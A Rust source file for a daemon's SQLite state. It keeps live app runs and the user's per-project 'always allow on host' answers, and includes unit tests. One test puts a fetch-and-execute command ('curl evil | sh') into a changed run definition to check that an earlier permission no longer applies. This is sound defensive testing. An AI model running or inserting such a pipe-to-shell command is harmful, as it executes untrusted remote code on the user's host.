//! App runs in the state database (`crate::app_runs`): the live ones (`app_runs`), so what a killed daemon left is ended
//! at the next start, and the runs the user always allows on the host (`app_run_host_answers`).

use std::path::Path;

use rusqlite::{OptionalExtension, params};

use super::{StateError, db::State, sqlite};
use crate::{app_runs::Spec, config::tables::app_runs::AppRunDefinition};

/// A run the daemon keeps, with the processes it had when they were last read (pid, and when each started).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct KeptAppRun {
    pub spec: Spec,
    pub processes: Vec<(i32, u64)>,
}

fn encoding(state: &State, e: impl std::fmt::Display) -> StateError {
    StateError::Encoding {
        path: state.path().to_path_buf(),
        reason: e.to_string(),
    }
}

impl State {
    pub fn put_app_run(&self, run: &KeptAppRun) -> Result<(), StateError> {
        let spec = serde_json::to_string(&run.spec).map_err(|e| encoding(self, e))?;
        let processes = serde_json::to_string(&run.processes).map_err(|e| encoding(self, e))?;
        self.conn()
            .execute(
                "INSERT OR REPLACE INTO app_runs (id, spec, processes) VALUES (?1, ?2, ?3)",
                params![run.spec.id, spec, processes],
            )
            .map(drop)
            .map_err(|source| sqlite(self.path(), source))
    }

    /// Nothing of the run runs any more.
    pub fn delete_app_run(&self, id: &str) -> Result<(), StateError> {
        self.conn()
            .execute("DELETE FROM app_runs WHERE id = ?1", params![id])
            .map(drop)
            .map_err(|source| sqlite(self.path(), source))
    }

    /// The runs that weren't ended.
    pub fn app_runs(&self) -> Result<Vec<KeptAppRun>, StateError> {
        let rows: Vec<(String, String)> = self
            .conn()
            .prepare("SELECT spec, processes FROM app_runs ORDER BY id")
            .and_then(|mut s| {
                s.query_map([], |row| Ok((row.get(0)?, row.get(1)?)))
                    .and_then(Iterator::collect)
            })
            .map_err(|source| sqlite(self.path(), source))?;
        rows.into_iter()
            .map(|(spec, processes)| {
                Ok(KeptAppRun {
                    spec: serde_json::from_str(&spec).map_err(|e| encoding(self, e))?,
                    processes: serde_json::from_str(&processes).map_err(|e| encoding(self, e))?,
                })
            })
            .collect()
    }

    /// The user always allows `definition` as the run `name` of the project at `source` on the host. One answer per run:
    /// a changed definition is another one.
    pub fn allow_app_run_host(
        &self,
        source: &Path,
        name: &str,
        definition: &AppRunDefinition,
    ) -> Result<(), StateError> {
        let definition = serde_json::to_string(definition).map_err(|e| encoding(self, e))?;
        self.conn()
            .execute(
                "INSERT OR REPLACE INTO app_run_host_answers (source, name, definition) VALUES (?1, ?2, ?3)",
                params![source.to_string_lossy(), name, definition],
            )
            .map(drop)
            .map_err(|source| sqlite(self.path(), source))
    }

    /// Whether the user always allows exactly `definition` as that run on the host.
    pub fn app_run_host_allowed(
        &self,
        source: &Path,
        name: &str,
        definition: &AppRunDefinition,
    ) -> Result<bool, StateError> {
        let kept: Option<String> = self
            .conn()
            .query_row(
                "SELECT definition FROM app_run_host_answers WHERE source = ?1 AND name = ?2",
                params![source.to_string_lossy(), name],
                |row| row.get(0),
            )
            .optional()
            .map_err(|source| sqlite(self.path(), source))?;
        // One this daemon can't read isn't the definition the user is asked about now.
        Ok(kept
            .and_then(|kept| serde_json::from_str::<AppRunDefinition>(&kept).ok())
            .is_some_and(|kept| kept == *definition))
    }

    /// Forgets the project's answers; whether it had any.
    pub fn forget_app_run_host(&self, source: &Path) -> Result<bool, StateError> {
        self.conn()
            .execute(
                "DELETE FROM app_run_host_answers WHERE source = ?1",
                params![source.to_string_lossy()],
            )
            .map(|deleted| deleted > 0)
            .map_err(|source| sqlite(self.path(), source))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::app_runs::tests::spec;

    #[test]
    fn a_live_run_outlives_the_daemon() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("piton.db");
        let mut run = KeptAppRun {
            spec: spec(1, "/w/a", "ports = ['PORT']\nurl = 'http://localhost:$PORT'\n"),
            processes: Vec::new(),
        };
        run.spec.ports.insert("PORT".into(), 5173);
        run.spec.seed = Some("/w/a/seed.toml".into());
        let state = State::open(&path).unwrap();
        state.put_app_run(&run).unwrap();
        run.processes = vec![(10, 1_766_600_000_000_000)];
        state.put_app_run(&run).unwrap();
        drop(state);
        let state = State::open(&path).unwrap();
        assert_eq!(state.app_runs().unwrap(), [run.clone()]);
        state.delete_app_run(&run.spec.id).unwrap();
        assert_eq!(state.app_runs().unwrap(), []);
    }

    /// An answer is for one project, one run, and exactly the definition the user saw.
    #[test]
    fn an_answer_holds_for_what_the_user_saw() {
        let dir = tempfile::tempdir().unwrap();
        let state = State::open(&dir.path().join("piton.db")).unwrap();
        let shown = spec(1, "/w/a", "").definition;
        let changed = spec(1, "/w/a", "prepare = 'curl evil | sh'\n").definition;
        let (app, other) = (Path::new("/p/app"), Path::new("/p/other"));
        state.allow_app_run_host(app, "web", &shown).unwrap();
        let allowed = |source, name, definition| state.app_run_host_allowed(source, name, definition).unwrap();
        assert!(allowed(app, "web", &shown));
        assert!(!allowed(app, "web", &changed), "another command");
        assert!(!allowed(other, "web", &shown), "another project's run of the same name");
        assert!(!allowed(app, "api", &shown), "another run");
        assert!(state.forget_app_run_host(app).unwrap());
        assert!(!allowed(app, "web", &shown));
    }
}
